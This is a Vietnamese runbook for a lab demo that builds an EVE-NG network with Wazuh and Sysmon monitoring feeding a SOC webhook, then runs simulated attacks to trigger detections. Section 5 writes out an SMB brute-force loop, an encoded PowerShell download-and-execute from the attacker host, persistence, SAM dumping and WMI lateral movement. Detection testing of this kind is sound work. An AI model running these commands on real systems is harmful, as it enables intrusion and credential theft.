# Runbook Triển Khai Demo EVE-NG + Wazuh OVA (172.16.65.143) -> TLCN_MULTI_AGENT

## 1. Bảng Quy Hoạch IP Chốt (`vmnet8` + Lab EVE-NG)

| Thiết bị | Interface | IP / Subnet | Gateway | Ghi chú |
|---|---|---|---|---|
| **Host (`TLCN_MULTI_AGENT`)** | `vmnet8` | `172.16.65.1/24` | — | Webhook `:8000`, Dashboard `:8501` |
| **VMware NAT Gateway** | `vmnet8` | `172.16.65.2/24` | Internet | Gateway `vmnet8` |
| **EVE-NG VM** | `pnet0` (`Cloud0`) | `172.16.65.128/24` | `172.16.65.2` | Node `Net` trên lab phải chọn `Management(Cloud0)` |
| **Wazuh Manager OVA** | `eth0` | `172.16.65.143/24` | `172.16.65.2` | Cổng `1514`, `1515`, `443` OPEN |
| **Router `R5`** | `e0/1` (`Net`) | `172.16.65.50/24` | `172.16.65.2` | `ip nat outside` |
| **Router `R5`** | `e0/0` (`R3`) | `192.168.10.1/24` | — | `ip nat inside` (LAN `Win1`/`Win2`) |
| **Router `R5`** | `e0/2` (`Linux`) | `203.0.113.1/24` | — | `ip nat inside` (Attacker net — giữ nguyên IP thật `203.0.113.10`) |
| **Switch `R3`** | `e0/0`, `e0/2`, `e0/3` | Layer 2 (VLAN 1) | — | Access phẳng |
| **`Win1`** | `e0` | `192.168.10.10/24` | `192.168.10.1` | DNS `8.8.8.8` · Wazuh Agent + Sysmon |
| **`Win2`** | `e0` | `192.168.10.20/24` | `192.168.10.1` | DNS `8.8.8.8` · Wazuh Agent + Sysmon |
| **`Linux` (Attacker)** | `e0` | `203.0.113.10/24` | `203.0.113.1` | DNS `8.8.8.8` |

---

## 2. Giai đoạn 2 — Cấu hình mạng trên EVE-NG

### 2.1. Router `R5` (Cisco IOS/IOL)
```cisco
enable
configure terminal
hostname R5

interface e0/1
 description TO_NET_VMNET8
 ip address 172.16.65.50 255.255.255.0
 ip nat outside
 no shutdown

interface e0/0
 description TO_LAN_WIN1_WIN2
 ip address 192.168.10.1 255.255.255.0
 ip nat inside
 no shutdown

interface e0/2
 description TO_ATTACKER_LINUX
 ip address 203.0.113.1 255.255.255.0
 ip nat inside
 no shutdown

ip route 0.0.0.0 0.0.0.0 172.16.65.2

access-list 10 permit 192.168.10.0 0.0.0.255
access-list 10 permit 203.0.113.0 0.0.0.255
ip nat inside source list 10 interface e0/1 overload

end
write memory
```

### 2.2. Switch `R3` (Cisco IOL L2)
```cisco
enable
configure terminal
hostname R3
interface range e0/0, e0/2 - 3
 switchport mode access
 switchport access vlan 1
 spanning-tree portfast
 no shutdown
end
write memory
```

### 2.3. Trên `Win1` & `Win2` (PowerShell Run as Administrator)
Thay `"Ethernet"` bằng tên card mạng thực tế nếu khác (`Get-NetAdapter`):
```powershell
# Trên Win1:
New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.10.10 -PrefixLength 24 -DefaultGateway 192.168.10.1
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8

# Trên Win2 (đổi IP thành 192.168.10.20):
# New-NetIPAddress -InterfaceAlias "Ethernet" -IPAddress 192.168.10.20 -PrefixLength 24 -DefaultGateway 192.168.10.1
# Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8

# Mở SMB/WinRM/ICMP trong lab để demo Brute-force & Lateral Movement
Enable-NetFirewallRule -DisplayGroup "File and Printer Sharing"
Enable-PSRemoting -Force
```

### 2.4. Trên `Linux` (Attacker)
```bash
sudo ip addr flush dev eth0
sudo ip addr add 203.0.113.10/24 dev eth0
sudo ip link set eth0 up
sudo ip route replace default via 203.0.113.1
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf
```

### 2.5. Kiểm chứng GĐ2 (chạy trên `Win1`)
```powershell
ping 192.168.10.20
ping 203.0.113.10
ping 172.16.65.143
Test-NetConnection 172.16.65.143 -Port 1514
Test-NetConnection 172.16.65.143 -Port 1515
```

---

## 3. Giai đoạn 3 — Cài Wazuh Agent `4.14.9` + Sysmon trên `Win1` & `Win2`

### 3.1. Cài Wazuh Agent (PowerShell Admin)
```powershell
# Trên Win1 (đổi WAZUH_AGENT_NAME='Win2' khi chạy trên Win2)
Invoke-WebRequest -Uri https://packages.wazuh.com/4.x/windows/wazuh-agent-4.14.9-1.msi -OutFile $env:TEMP\wazuh-agent.msi
msiexec.exe /i $env:TEMP\wazuh-agent.msi /q WAZUH_MANAGER='172.16.65.143' WAZUH_AGENT_NAME='Win1' WAZUH_REGISTRATION_SERVER='172.16.65.143'
NET START WazuhSvc
```

### 3.2. Cài Sysmon + bật Event Log cần thiết (PowerShell Admin trên cả `Win1` & `Win2`)
```powershell
mkdir C:\Sysmon -Force | Out-Null
Invoke-WebRequest -Uri https://live.sysinternals.com/Sysmon64.exe -OutFile C:\Sysmon\Sysmon64.exe
Invoke-WebRequest -Uri https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml -OutFile C:\Sysmon\sysmonconfig.xml
C:\Sysmon\Sysmon64.exe -accepteula -i C:\Sysmon\sysmonconfig.xml

# Bật Audit Logon Failure & PowerShell Script Block Logging (Event ID 4625 & 4104)
auditpol /set /subcategory:"Logon" /success:enable /failure:enable
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f
mkdir C:\Demo_Data -Force | Out-Null
```

### 3.3. Bổ sung vào `C:\Program Files (x86)\ossec-agent\ossec.conf` (trước thẻ `</ossec_config>`)
```xml
<localfile>
  <location>Microsoft-Windows-Sysmon/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
<localfile>
  <location>Microsoft-Windows-PowerShell/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```
*(Nếu demo Ransomware FIM, thêm `<directories realtime="yes">C:\Demo_Data</directories>` vào trong `<syscheck>`.)*
Khởi động lại Agent:
```powershell
Restart-Service WazuhSvc
```

---

## 4. Giai đoạn 4 — Deploy Webhook Integration lên Wazuh OVA (`172.16.65.143`)

Chạy từ máy Host (`/home/nam/Desktop/TLCN_Nam/TLCN_MULTI_AGENT`):
```bash
scp scripts/eve_demo/custom-soc-webhook.py wazuh-user@172.16.65.143:/tmp/custom-soc-webhook.py
scp scripts/eve_demo/local_rules.xml wazuh-user@172.16.65.143:/tmp/local_rules.xml
```

Trên shell của **Wazuh OVA (`172.16.65.143`)**:
```bash
sudo mv /tmp/custom-soc-webhook.py /var/ossec/integrations/custom-soc-webhook.py
sudo chown root:wazuh /var/ossec/integrations/custom-soc-webhook.py
sudo chmod 750 /var/ossec/integrations/custom-soc-webhook.py

# Sao lưu rồi cài local_rules.xml
sudo cp /var/ossec/etc/rules/local_rules.xml /var/ossec/etc/rules/local_rules.xml.bak 2>/dev/null || true
sudo mv /tmp/local_rules.xml /var/ossec/etc/rules/local_rules.xml
sudo chown root:wazuh /var/ossec/etc/rules/local_rules.xml
sudo chmod 660 /var/ossec/etc/rules/local_rules.xml
```

Mở `/var/ossec/etc/ossec.conf` (`sudo nano /var/ossec/etc/ossec.conf`), thêm vào trước `</ossec_config>`:
```xml
<integration>
  <name>custom-soc-webhook.py</name>
  <hook_url>http://172.16.65.1:8000/api/v1/webhooks/wazuh</hook_url>
  <api_key>soc-demo-secret-2026</api_key>
  <level>7</level>
  <alert_format>json</alert_format>
</integration>
```

Kiểm tra XML rules + khởi động lại Manager:
```bash
sudo /var/ossec/bin/wazuh-analysisd -t
sudo systemctl restart wazuh-manager
```

Khởi chạy hệ thống SOC trên Host và kiểm chứng kết nối từ Wazuh OVA:
```bash
# Trên Host:
cd /home/nam/Desktop/TLCN_Nam/TLCN_MULTI_AGENT
.venv/bin/python run_live_soc.py

# Trên Wazuh OVA (phải trả HTTP 200):
curl -i http://172.16.65.1:8000/api/v1/health
```

---

## 5. Giai đoạn 5 — Kịch bản Lệnh Demo Trước Hội Đồng

### Kịch bản 1: Brute-force SMB từ `Linux (203.0.113.10)` -> `Win1 (192.168.10.10)`
```bash
# Trên Linux attacker: thử sai 8 lần để kích hoạt Rule 60122 / 60204 (level 10)
for i in $(seq 1 8); do
  smbclient -L //192.168.10.10 -U Administrator%WrongPass$i >/dev/null 2>&1 || true
done
```

### Kịch bản 2: PowerShell Base64 + Tải Payload từ `Linux` + Persistence + Dump SAM + Lateral Movement `Win1 -> Win2`
1. Trên `Linux (203.0.113.10)`, tạo payload text vô hại & bật HTTP server:
   ```bash
   echo 'Write-Output "SOC Demo Beacon OK"' > stage.ps1
   python3 -m http.server 8080
   ```
2. Trên `Win1 (192.168.10.10)` (PowerShell):
   ```powershell
   # Tạo lệnh Base64 (tải stage.ps1 từ 203.0.113.10)
   $cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://203.0.113.10:8080/stage.ps1")'
   $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
   powershell.exe -NoProfile -EncodedCommand $b64

   # Mô phỏng Persistence (tạo tác vụ test rồi xóa sau demo)
   schtasks /create /tn "SOC_Demo_Updater" /tr "powershell.exe -NoP -c exit" /sc daily /f

   # Mô phỏng Credential Dumping (Rule 100102 level 12 -> Agent 05 bảo vệ SAM/LSASS)
   reg save HKLM\SAM C:\Demo_Data\sam.bak /y
   ```
3. Mô phỏng Lateral Movement từ `Win1` sang `Win2`:
   ```powershell
   net use \\192.168.10.20\C$ /user:Win2\Administrator "<Password>"
   wmic /node:192.168.10.20 process call create "cmd.exe /c hostname > C:\temp_lm.txt"
   ```

### Kịch bản 3: Truy vấn PI Active Mode / SOC Copilot trên Dashboard (`http://localhost:8501`)
Gõ trực tiếp trên giao diện Copilot:
> *"Phân tích nguyên nhân gốc rễ, giải mã lệnh PowerShell tấn công từ IP 203.0.113.10 và đề xuất hướng cô lập Win1, Win2."*
